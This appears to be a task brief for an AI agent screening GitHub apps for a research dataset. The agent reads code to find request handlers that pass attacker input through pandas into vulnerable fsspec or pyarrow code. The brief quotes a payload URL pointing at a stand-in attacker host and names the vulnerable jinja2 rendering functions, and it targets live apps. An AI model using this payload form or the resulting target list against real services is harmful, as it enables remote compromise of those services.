# Search: simple transitive real apps (2 hops or more), where the app passes the attacker's data to M per request

Context: VEX-DS (a research dataset of vulnerable/not-vulnerable programs, verified by running an exploit in a local
sandbox) wants more real-world TRANSITIVE apps: the app calls a package M, and M's code calls the vulnerable library L
(app -> M -> L, 2 hops; more is fine). "Simple" means the shape of the admitted dtale and openml.org cases
(an upload -> `pandas.read_parquet` -> pyarrow), so that the not_affected transformations can be applied to the
APP's code:
- the app's own code calls M on each request (not once at startup), passing request data (a query/body field, an
  uploaded file, a URL the user submits) as an argument;
- small, starts without external services (no DB, vector store, cloud keys) or with ones the app can replace by
  in-process equivalents; Python >= 3.8;
- ideally nothing installed requires L except optionally M, so `pip uninstall L` leaves `pip check` clean.
Authorized: past commits of maintained apps, and live apps (owners told afterwards), may later be run LOCALLY only.
This search is READ-ONLY: you read code, run GitHub searches, and write verdicts. You run nothing else.

## Pair A (new, first): pandas -> fsspec, CVE-2026-104851 (GHSA-27vj-qcqg-25rc), fsspec >=0.9.0,<2026.6.0
fsspec's ReferenceFileSystem renders the attacker's reference JSON with an unsandboxed `jinja2.Template`
(fsspec/implementations/reference.py `_process_gen`, `_process_templates`, `_render_jinja`). The admitted
titiler-eopf PoC sent the URL `reference://::http://<attacker>/ref.json` (fsspec chain syntax), see
~/vexds-work/realapps/NOTES.md lines 20-45 and the earlier fsspec screens ~/vexds-work/screen-fsspec-2026-11-05/,
~/vexds-work/screen-fsspec-deep-2026-12-02/ (do not re-screen those repos).
1. FIRST verify reachability in pandas' code (read it from a pandas wheel or source; no install, no run):
   `pandas/io/common.py` `is_fsspec_url` / `get_handle` / `_get_filepath_or_buffer`: does a user string like
   `reference://::http://host/ref.json` (or another fsspec chain form) reach `fsspec.open`/`url_to_fs` for
   `read_csv`, `read_json`, `read_parquet`, `read_excel`? In which pandas versions? Does anything (e.g. a
   `storage_options` requirement, an http check) block it? Write the answer with file:line into PANDAS-FSSPEC.md.
   If it is blocked in every pandas version that can coexist with an affected fsspec, say so and stop pair A.
2. If reachable: find apps whose request handlers pass a user-supplied URL/path to pandas readers
   (`pd.read_csv(url)` etc. on a query/body/form field, e.g. "load data from URL", "import dataset" features), with
   fsspec < 2026.6.0 installed at the commit (pinned or locked; note whether fsspec is a direct dep or only pulled in).
   Use `gh search code` (keep it to ~30 searches; the API is rate limited) and the crawl data already on disk
   (~/vexds-work/crawl-*/, ~/vexds-work/crawl-transitive-*/).

## Pair B (more of the known kind): pandas -> pyarrow, CVE-2023-47248, pyarrow 0.14.0-14.0.0
An uploaded file passed to `pd.read_parquet` / `read_feather` / `read_orc` in a request handler (dtale 650a746 and
openml.org 0961cb8 are admitted; see ~/vexds-work/screen-pyarrow-2026-11-05/REPORT.md and the other
screen-pyarrow-*/ folders, do not re-screen their repos). Past commits only (the fix is from 2023-11).

## For each candidate, decide
1. An APP (web service/API, bot, worker taking outside input), not a library, notebook, tutorial or test?
2. At a commit with an affected L (record commit, L's and M's pins): the route and full call chain with file:line,
   the HOP COUNT, whether the app's own call to M is per request with the attacker's value as an argument, auth.
3. Runnable in a sandbox: Python version, services at start, model downloads. Does anything else installed require L?
Verdict: STRONG (simple shape, both conditions, runnable), MAYBE (one open question: say which), NO (why).

## Rules
- Clone with `git clone --filter=blob:limit=200k <url> ~/vexds-work/realapps/<owner>__<name>` (reuse if present; a
  `git worktree` for another commit so existing clones stay unchanged). Never clone into /tmp. Do not edit tracked
  files in existing clones, do not run Docker, do not install packages, do not run apps or exploits, do not
  contact any deployment or owner.
- One file per repo: ~/vexds-work/screen-simple-transitive-2026-12-02/<owner>__<name>.md (verdict on line 1, evidence).
- REPORT.md at the end: PANDAS-FSSPEC.md's conclusion in 3 lines, then a table
  `pair | repo | commit | VERDICT | hops | route (<=25 words) | live?`, STRONG first.
- Final answer: the reachability conclusion, the STRONG and MAYBE lines, and counts per verdict.
